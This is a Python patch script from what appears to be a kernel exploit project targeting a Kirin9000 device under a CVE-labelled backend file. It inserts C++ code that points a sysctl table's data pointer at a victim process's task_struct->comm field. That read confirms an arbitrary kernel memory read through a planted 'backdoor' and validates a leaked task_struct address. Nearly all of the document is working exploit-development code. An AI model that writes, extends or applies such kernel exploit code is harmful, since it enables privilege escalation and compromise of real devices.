#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Add GLK_L5_ORACLE=comm: point boot_id's ctl_table.data at the victim's
task->comm so the readback both proves the 16-byte kernel read and validates
the perf task_struct leak ("ghostleaf_012345")."""
import io

P = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
s = io.open(P, encoding='utf-8').read()

OLD = """                if (spec != nullptr && spec[0] != '\\0' &&
                    !(spec[0] == '1' && spec[1] == '\\0')) {
                    l5_oracle_v2 = static_cast<uintptr_t>(std::strtoull(spec, nullptr, 16));
                }"""

NEW = """                if (spec != nullptr && spec[0] != '\\0' &&
                    !(spec[0] == '1' && spec[1] == '\\0')) {
                    /* "comm": read the victim's task_struct->comm through the
                     * backdoor.  The victim sets PR_SET_NAME to a fixed ASCII
                     * string, so the readback proves two things at once -- the
                     * 16-byte kernel read works, and the perf task_struct leak
                     * points at the victim (its +0x08 side store lands inside
                     * comm, which is cosmetic). */
                    if (spec[0] == 'c' && spec[1] == 'o' && spec[2] == 'm') {
                        l5_oracle_v2 = child_task +
                                       ghostlock::profile::task_comm_off();
                    } else {
                        l5_oracle_v2 =
                            static_cast<uintptr_t>(std::strtoull(spec, nullptr, 16));
                    }
                }"""

assert OLD in s, 'pattern not found'
s = s.replace(OLD, NEW)
io.open(P, 'w', encoding='utf-8', newline='\n').write(s)
print('comm mode added')
